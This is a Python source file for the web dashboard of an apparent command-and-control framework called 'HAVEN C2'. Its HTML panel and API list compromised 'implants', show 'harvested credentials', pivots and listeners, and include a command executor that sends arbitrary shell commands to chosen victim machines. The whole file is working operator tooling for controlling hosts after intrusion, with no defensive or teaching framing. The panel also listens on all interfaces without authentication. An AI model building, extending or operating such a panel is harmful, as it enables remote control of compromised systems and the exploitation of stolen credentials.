#!/usr/bin/env python3
"""
HAVEN ULTIMATE — Professional Web Dashboard
"""

import json
import time
import logging
from datetime import datetime
from aiohttp import web

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.server import manager, db, pivot_manager


class WebDashboard:
    def __init__(self, host: str = "0.0.0.0", port: int = 8080):
        self.host = host
        self.port = port
        self._runner = None
        self._site = None

    async def _handle_index(self, request):
        return web.Response(
            text="""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>HAVEN C2 — Dashboard</title>
    <style>
        /* ─── Reset & Base ─── */
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Oxygen, Ubuntu, sans-serif;
            background: #0b0e14;
            color: #e8edf5;
            min-height: 100vh;
            padding: 20px;
        }
        
        /* ─── Scrollbar ─── */
        ::-webkit-scrollbar { width: 6px; }
        ::-webkit-scrollbar-track { background: #161b24; }
        ::-webkit-scrollbar-thumb { background: #00ff88; border-radius: 3px; }

        /* ─── Header ─── */
        .header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 16px 24px;
            background: #131a24;
            border-radius: 12px;
            border: 1px solid #1e2937;
            margin-bottom: 24px;
            flex-wrap: wrap;
            gap: 12px;
        }
        .header-left { display: flex; align-items: center; gap: 16px; }
        .header-left h1 {
            font-size: 24px;
            font-weight: 700;
            background: linear-gradient(135deg, #00ff88, #00cc6a);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
            letter-spacing: 1px;
        }
        .header-left .version {
            font-size: 12px;
            color: #5a6a7e;
            background: #1a2330;
            padding: 2px 12px;
            border-radius: 20px;
            border: 1px solid #1e2937;
        }
        .header-right {
            display: flex;
            align-items: center;
            gap: 16px;
            font-size: 13px;
            color: #7a8a9e;
        }
        .header-right .status-dot {
            display: inline-block;
            width: 8px;
            height: 8px;
            background: #00ff88;
            border-radius: 50%;
            animation: pulse 2s infinite;
        }
        @keyframes pulse {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.3; }
        }
        .header-right .btn-refresh {
            background: #1a2330;
            border: 1px solid #1e2937;
            color: #aabbcc;
            padding: 6px 16px;
            border-radius: 6px;
            cursor: pointer;
            font-size: 13px;
            transition: all 0.2s;
        }
        .header-right .btn-refresh:hover {
            background: #1e2a3a;
            border-color: #00ff88;
            color: #00ff88;
        }

        /* ─── Stats Grid ─── */
        .stats-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(180px, 1fr));
            gap: 16px;
            margin-bottom: 24px;
        }
        .stat-card {
            background: #131a24;
            border: 1px solid #1e2937;
            border-radius: 10px;
            padding: 18px 20px;
            transition: border-color 0.3s;
        }
        .stat-card:hover { border-color: #00ff88; }
        .stat-card .number {
            font-size: 32px;
            font-weight: 700;
            color: #00ff88;
            line-height: 1.2;
        }
        .stat-card .label {
            font-size: 12px;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            color: #6a7a8e;
            margin-top: 4px;
        }
        .stat-card .sub {
            font-size: 12px;
            color: #4a5a6e;
            margin-top: 2px;
        }
        .stat-card.danger .number { color: #ff4757; }
        .stat-card.warning .number { color: #ffa502; }
        .stat-card.info .number { color: #4fc3f7; }

        /* ─── Card ─── */
        .card {
            background: #131a24;
            border: 1px solid #1e2937;
            border-radius: 10px;
            padding: 20px;
            margin-bottom: 20px;
        }
        .card-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 16px;
            flex-wrap: wrap;
            gap: 8px;
        }
        .card-header h2 {
            font-size: 16px;
            font-weight: 600;
            color: #c8d8e8;
        }
        .card-header .badge {
            background: #1a2330;
            padding: 2px 12px;
            border-radius: 20px;
            font-size: 12px;
            color: #7a8a9e;
            border: 1px solid #1e2937;
        }
        .card-header .badge.active { border-color: #00ff88; color: #00ff88; }

        /* ─── Tables ─── */
        .table-wrap { overflow-x: auto; }
        table { width: 100%; border-collapse: collapse; font-size: 14px; }
        thead th {
            text-align: left;
            padding: 10px 12px;
            color: #6a7a8e;
            font-weight: 500;
            font-size: 11px;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            border-bottom: 1px solid #1e2937;
            position: sticky;
            top: 0;
            background: #131a24;
        }
        tbody td {
            padding: 10px 12px;
            border-bottom: 1px solid #0f1720;
            color: #d8e0e8;
        }
        tbody tr:hover td { background: #0f1720; }
        tbody tr:last-child td { border-bottom: none; }

        /* ─── Status Badges ─── */
        .status {
            display: inline-block;
            padding: 2px 10px;
            border-radius: 20px;
            font-size: 11px;
            font-weight: 500;
            text-transform: capitalize;
        }
        .status-active { background: rgba(0, 255, 136, 0.15); color: #00ff88; }
        .status-killed { background: rgba(255, 71, 87, 0.15); color: #ff4757; }
        .status-lost { background: rgba(255, 165, 2, 0.15); color: #ffa502; }
        .status-pending { background: rgba(79, 195, 247, 0.15); color: #4fc3f7; }
        .status-completed { background: rgba(0, 255, 136, 0.1); color: #00cc88; }
        .status-failed { background: rgba(255, 71, 87, 0.1); color: #ff4757; }

        /* ─── Command Row ─── */
        .cmd-row {
            display: flex;
            gap: 10px;
            flex-wrap: wrap;
            align-items: center;
        }
        .cmd-row select,
        .cmd-row input {
            background: #0b0e14;
            border: 1px solid #1e2937;
            border-radius: 6px;
            padding: 8px 14px;
            color: #e8edf5;
            font-size: 13px;
            font-family: 'Courier New', monospace;
            min-width: 140px;
            flex: 1;
            transition: border-color 0.2s;
        }
        .cmd-row select:focus,
        .cmd-row input:focus {
            outline: none;
            border-color: #00ff88;
        }
        .cmd-row select option { background: #131a24; }

        .btn {
            background: #00ff88;
            border: none;
            color: #0b0e14;
            padding: 8px 20px;
            border-radius: 6px;
            font-weight: 600;
            font-size: 13px;
            cursor: pointer;
            transition: all 0.2s;
        }
        .btn:hover { background: #00cc6a; transform: scale(1.02); }
        .btn-secondary {
            background: #1a2330;
            color: #aabbcc;
            border: 1px solid #1e2937;
        }
        .btn-secondary:hover { background: #1e2a3a; color: #00ff88; border-color: #00ff88; transform: none; }
        .btn-danger { background: #ff4757; color: #fff; }
        .btn-danger:hover { background: #e0313f; }

        .cmd-result {
            margin-top: 10px;
            padding: 10px 14px;
            background: #0b0e14;
            border-radius: 6px;
            font-family: 'Courier New', monospace;
            font-size: 13px;
            min-height: 36px;
            color: #7a8a9e;
            border: 1px solid #1e2937;
        }
        .cmd-result.success { color: #00ff88; border-color: #00ff88; }
        .cmd-result.error { color: #ff4757; border-color: #ff4757; }
        .cmd-result.sending { color: #ffa502; border-color: #ffa502; }

        /* ─── Terminal Logs ─── */
        .log-container {
            background: #0b0e14;
            border-radius: 6px;
            padding: 12px 16px;
            font-family: 'Courier New', monospace;
            font-size: 12px;
            max-height: 150px;
            overflow-y: auto;
            border: 1px solid #1e2937;
            min-height: 80px;
        }
        .log-container .log-entry {
            padding: 2px 0;
            border-bottom: 1px solid #0f1720;
            color: #7a8a9e;
        }
        .log-container .log-entry .time { color: #3a4a5e; }
        .log-container .log-entry.info { color: #4fc3f7; }
        .log-container .log-entry.success { color: #00ff88; }
        .log-container .log-entry.error { color: #ff4757; }
        .log-container .log-entry.warning { color: #ffa502; }

        /* ─── Empty State ─── */
        .empty {
            text-align: center;
            padding: 30px 0;
            color: #3a4a5e;
            font-size: 14px;
        }

        /* ─── Responsive ─── */
        @media (max-width: 768px) {
            body { padding: 12px; }
            .header { padding: 12px 16px; flex-direction: column; align-items: stretch; }
            .header-left { justify-content: center; }
            .header-right { justify-content: center; flex-wrap: wrap; }
            .stats-grid { grid-template-columns: repeat(2, 1fr); }
            .cmd-row { flex-direction: column; }
            .cmd-row select, .cmd-row input { min-width: 100%; }
        }
        @media (max-width: 480px) {
            .stats-grid { grid-template-columns: 1fr; }
        }
    </style>
</head>
<body>

    <!-- ─── HEADER ─── -->
    <header class="header">
        <div class="header-left">
            <h1>⚡ HAVEN</h1>
            <span class="version">v3.0</span>
        </div>
        <div class="header-right">
            <span><span class="status-dot"></span> Live</span>
            <span id="last-updated">Updating...</span>
            <button class="btn-refresh" onclick="refreshData()">⟳ Refresh</button>
        </div>
    </header>

    <!-- ─── STATS ─── -->
    <div class="stats-grid" id="stats">
        <div class="stat-card"><div class="number" id="stat-total">—</div><div class="label">Total Implants</div></div>
        <div class="stat-card"><div class="number" id="stat-active">—</div><div class="label">Active</div></div>
        <div class="stat-card warning"><div class="number" id="stat-tasks">—</div><div class="label">Tasks</div></div>
        <div class="stat-card info"><div class="number" id="stat-creds">—</div><div class="label">Credentials</div></div>
        <div class="stat-card"><div class="number" id="stat-pivots">—</div><div class="label">Active Pivots</div></div>
        <div class="stat-card"><div class="number" id="stat-listeners">—</div><div class="label">Listeners</div></div>
    </div>

    <!-- ─── IMPLANTS ─── -->
    <div class="card">
        <div class="card-header">
            <h2>🖥️ Implants</h2>
            <span class="badge" id="implant-count">0</span>
        </div>
        <div class="table-wrap">
            <table>
                <thead><tr><th>ID</th><th>Hostname</th><th>User</th><th>IP</th><th>OS</th><th>Sleep</th><th>Status</th></tr></thead>
                <tbody id="implant-body"><tr><td colspan="7" class="empty">No implants connected</td></tr></tbody>
            </table>
        </div>
    </div>

    <!-- ─── TASKS ─── -->
    <div class="card">
        <div class="card-header">
            <h2>📋 Recent Tasks</h2>
            <span class="badge" id="task-count">0</span>
        </div>
        <div class="table-wrap">
            <table>
                <thead><tr><th>ID</th><th>Implant</th><th>Command</th><th>Status</th><th>Time</th></tr></thead>
                <tbody id="task-body"><tr><td colspan="5" class="empty">No tasks</td></tr></tbody>
            </table>
        </div>
    </div>

    <!-- ─── CREDENTIALS ─── -->
    <div class="card">
        <div class="card-header">
            <h2>🔑 Harvested Credentials</h2>
            <span class="badge" id="cred-count">0</span>
        </div>
        <div class="table-wrap">
            <table>
                <thead><tr><th>Username</th><th>Password / Hash</th><th>Domain</th><th>Source</th></tr></thead>
                <tbody id="cred-body"><tr><td colspan="4" class="empty">No credentials harvested</td></tr></tbody>
            </table>
        </div>
    </div>

    <!-- ─── COMMAND EXECUTOR ─── -->
    <div class="card">
        <div class="card-header">
            <h2>⌨️ Command Executor</h2>
            <span class="badge active">Execute</span>
        </div>
        <div class="cmd-row">
            <select id="cmd-implant"><option value="">— Select Implant —</option></select>
            <input type="text" id="cmd-command" placeholder="whoami / ipconfig / systeminfo ..." autocomplete="off">
            <button class="btn" onclick="executeCommand()">▶ Execute</button>
            <button class="btn btn-secondary" onclick="document.getElementById('cmd-command').value=''">Clear</button>
        </div>
        <div class="cmd-result" id="cmd-result">Ready</div>
    </div>

    <!-- ─── LOGS ─── -->
    <div class="card">
        <div class="card-header">
            <h2>📜 Activity Log</h2>
            <span class="badge">Live</span>
        </div>
        <div class="log-container" id="log-container">
            <div class="log-entry info"><span class="time">[HAVEN]</span> Dashboard initialized</div>
        </div>
    </div>

    <!-- ─── JAVASCRIPT ─── -->
    <script>
        // ─── Logging ──────────────────────────────────────────
        function addLog(message, type = 'info') {
            const container = document.getElementById('log-container');
            const time = new Date().toLocaleTimeString();
            const entry = document.createElement('div');
            entry.className = 'log-entry ' + type;
            entry.innerHTML = '<span class="time">[' + time + ']</span> ' + message;
            container.appendChild(entry);
            container.scrollTop = container.scrollHeight;
            if (container.children.length > 50) container.removeChild(container.firstChild);
        }

        // ─── API Fetch ────────────────────────────────────────
        async function fetchAPI(endpoint) {
            try {
                const r = await fetch('/api/' + endpoint);
                if (!r.ok) throw new Error('HTTP ' + r.status);
                return await r.json();
            } catch (e) {
                addLog('Failed to fetch /api/' + endpoint + ': ' + e.message, 'error');
                return null;
            }
        }

        // ─── Refresh Data ─────────────────────────────────────
        async function refreshData() {
            addLog('Refreshing data...', 'info');
            const [implants, stats, tasks, creds, pivots, listeners] = await Promise.all([
                fetchAPI('implants'),
                fetchAPI('stats'),
                fetchAPI('tasks'),
                fetchAPI('credentials'),
                fetchAPI('pivots'),
                fetchAPI('listeners')
            ]);
            if (implants) updateImplants(implants);
            if (stats) updateStats(stats);
            if (tasks) updateTasks(tasks);
            if (creds) updateCredentials(creds);
            if (pivots) updatePivots(pivots);
            if (listeners) updateListeners(listeners);
            document.getElementById('last-updated').textContent = 'Updated: ' + new Date().toLocaleString();
            addLog('Data refreshed', 'success');
        }

        // ─── Update Stats ─────────────────────────────────────
        function updateStats(s) {
            document.getElementById('stat-total').textContent = s.total_implants || 0;
            document.getElementById('stat-active').textContent = s.active_implants || 0;
            document.getElementById('stat-tasks').textContent = s.total_tasks || 0;
            document.getElementById('stat-creds').textContent = s.total_credentials || 0;
            document.getElementById('stat-pivots').textContent = s.active_pivots || 0;
            document.getElementById('stat-listeners').textContent = s.total_listeners || 0;
        }

        // ─── Update Implants ──────────────────────────────────
        function updateImplants(data) {
            const body = document.getElementById('implant-body');
            document.getElementById('implant-count').textContent = data.length;
            if (!data || !data.length) {
                body.innerHTML = '<tr><td colspan="7" class="empty">No implants connected</td></tr>';
                return;
            }
            let html = '';
            data.forEach(i => {
                const statusClass = 'status-' + (i.status || 'lost');
                html += '<tr>' +
                    '<td><code style="font-size:12px;">' + (i.id || '').slice(0, 8) + '</code></td>' +
                    '<td>' + (i.hostname || 'N/A') + '</td>' +
                    '<td>' + (i.username || 'N/A') + '</td>' +
                    '<td>' + (i.ip || 'N/A') + '</td>' +
                    '<td>' + (i.os || i.platform || 'N/A') + '</td>' +
                    '<td>' + (i.sleep || '?') + 's</td>' +
                    '<td><span class="status ' + statusClass + '">' + (i.status || 'unknown') + '</span></td>' +
                '</tr>';
            });
            body.innerHTML = html;

            // Update command dropdown
            const sel = document.getElementById('cmd-implant');
            sel.innerHTML = '<option value="">— Select Implant —</option>';
            data.forEach(i => {
                if (i.status === 'active') {
                    const o = document.createElement('option');
                    o.value = i.id;
                    o.textContent = (i.hostname || i.id || '').slice(0, 24);
                    sel.appendChild(o);
                }
            });
        }

        // ─── Update Tasks ─────────────────────────────────────
        function updateTasks(data) {
            const body = document.getElementById('task-body');
            document.getElementById('task-count').textContent = data ? data.length : 0;
            if (!data || !data.length) {
                body.innerHTML = '<tr><td colspan="5" class="empty">No tasks</td></tr>';
                return;
            }
            let html = '';
            data.slice(0, 30).forEach(t => {
                const statusClass = 'status-' + (t.status || 'pending');
                html += '<tr>' +
                    '<td>' + (t.id || 'N/A') + '</td>' +
                    '<td><code style="font-size:12px;">' + (t.implant_id || '').slice(0, 8) + '</code></td>' +
                    '<td style="font-family:monospace;font-size:12px;max-width:300px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;">' + (t.command || 'N/A') + '</td>' +
                    '<td><span class="status ' + statusClass + '">' + (t.status || 'pending') + '</span></td>' +
                    '<td>' + (t.issued ? new Date(t.issued).toLocaleTimeString() : 'N/A') + '</td>' +
                '</tr>';
            });
            body.innerHTML = html;
        }

        // ─── Update Credentials ───────────────────────────────
        function updateCredentials(data) {
            const body = document.getElementById('cred-body');
            document.getElementById('cred-count').textContent = data ? data.length : 0;
            if (!data || !data.length) {
                body.innerHTML = '<tr><td colspan="4" class="empty">No credentials harvested</td></tr>';
                return;
            }
            let html = '';
            data.slice(0, 30).forEach(c => {
                html += '<tr>' +
                    '<td>' + (c.username || 'N/A') + '</td>' +
                    '<td>' + (c.password ? '****' : c.hash ? '[HASH]' : 'N/A') + '</td>' +
                    '<td>' + (c.domain || 'N/A') + '</td>' +
                    '<td><span style="font-size:11px;background:#1a2330;padding:2px 8px;border-radius:4px;">' + (c.source || 'unknown') + '</span></td>' +
                '</tr>';
            });
            body.innerHTML = html;
        }

        // ─── Update Pivots ────────────────────────────────────
        function updatePivots(data) {
            // Store for stats only
        }

        // ─── Update Listeners ──────────────────────────────────
        function updateListeners(data) {
            // Store for stats only
        }

        // ─── Execute Command ──────────────────────────────────
        async function executeCommand() {
            const implant = document.getElementById('cmd-implant').value;
            const cmd = document.getElementById('cmd-command').value.trim();
            const resultEl = document.getElementById('cmd-result');

            if (!implant) {
                resultEl.textContent = '❌ Please select an implant';
                resultEl.className = 'cmd-result error';
                return;
            }
            if (!cmd) {
                resultEl.textContent = '❌ Please enter a command';
                resultEl.className = 'cmd-result error';
                return;
            }

            resultEl.textContent = '⏳ Sending command...';
            resultEl.className = 'cmd-result sending';

            try {
                const r = await fetch('/api/task', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ implant_id: implant, command: cmd })
                });
                const d = await r.json();

                if (d.status === 'ok') {
                    resultEl.textContent = '✅ Task ' + d.task_id + ' issued: ' + cmd;
                    resultEl.className = 'cmd-result success';
                    addLog('Executed "' + cmd + '" on ' + implant.slice(0, 8), 'success');
                    setTimeout(refreshData, 1500);
                } else {
                    resultEl.textContent = '❌ ' + (d.message || 'Failed');
                    resultEl.className = 'cmd-result error';
                }
            } catch (e) {
                resultEl.textContent = '❌ ' + e.message;
                resultEl.className = 'cmd-result error';
            }
        }

        // ─── Keyboard Shortcuts ────────────────────────────────
        document.getElementById('cmd-command').addEventListener('keydown', function(e) {
            if (e.key === 'Enter') executeCommand();
        });

        // ─── Auto-Refresh ──────────────────────────────────────
        refreshData();
        setInterval(refreshData, 5000);
    </script>
</body>
</html>""",
            content_type="text/html"
        )

    async def _api_implants(self, request):
        return web.json_response(manager.list())

    async def _api_stats(self, request):
        implants = manager.list()
        tasks = manager.get_all_tasks(1000)
        creds = manager.get_credentials()
        pivots = pivot_manager.list_pivots()
        listeners = db.query("SELECT name, active FROM listeners")
        return web.json_response({
            "total_implants": len(implants),
            "active_implants": len([i for i in implants if i.get("status") == "active"]),
            "total_tasks": len(tasks),
            "total_credentials": len(creds),
            "active_pivots": len([p for p in pivots if p.get("status") == "active"]),
            "total_listeners": len([l for l in listeners if l[1]])
        })

    async def _api_tasks(self, request):
        return web.json_response(manager.get_all_tasks(100))

    async def _api_credentials(self, request):
        return web.json_response(manager.get_credentials())

    async def _api_pivots(self, request):
        return web.json_response(pivot_manager.list_pivots())

    async def _api_listeners(self, request):
        result = db.query("SELECT name, protocol, host, port, active FROM listeners")
        return web.json_response([{
            "name": r[0],
            "protocol": r[1],
            "host": r[2],
            "port": r[3],
            "active": bool(r[4])
        } for r in result])

    async def _api_task(self, request):
        try:
            data = await request.json()
            implant_id = data.get("implant_id")
            command = data.get("command")
            if not implant_id or not command:
                return web.json_response({"status": "error", "message": "Missing fields"}, status=400)
            task_id = manager.add_task(implant_id, command)
            if task_id:
                return web.json_response({"status": "ok", "task_id": task_id})
            return web.json_response({"status": "error", "message": "Implant not found"}, status=404)
        except Exception as e:
            return web.json_response({"status": "error", "message": str(e)}, status=400)

    async def start(self):
        app = web.Application()
        app.router.add_get("/", self._handle_index)
        app.router.add_get("/api/implants", self._api_implants)
        app.router.add_get("/api/stats", self._api_stats)
        app.router.add_get("/api/tasks", self._api_tasks)
        app.router.add_get("/api/credentials", self._api_credentials)
        app.router.add_get("/api/pivots", self._api_pivots)
        app.router.add_get("/api/listeners", self._api_listeners)
        app.router.add_post("/api/task", self._api_task)

        self._runner = web.AppRunner(app)
        await self._runner.setup()
        self._site = web.TCPSite(self._runner, self.host, self.port)
        await self._site.start()
        print(f"[+] Dashboard listening on http://{self.host}:{self.port}")

    async def stop(self):
        if self._site:
            await self._site.stop()
        if self._runner:
            await self._runner.cleanup()
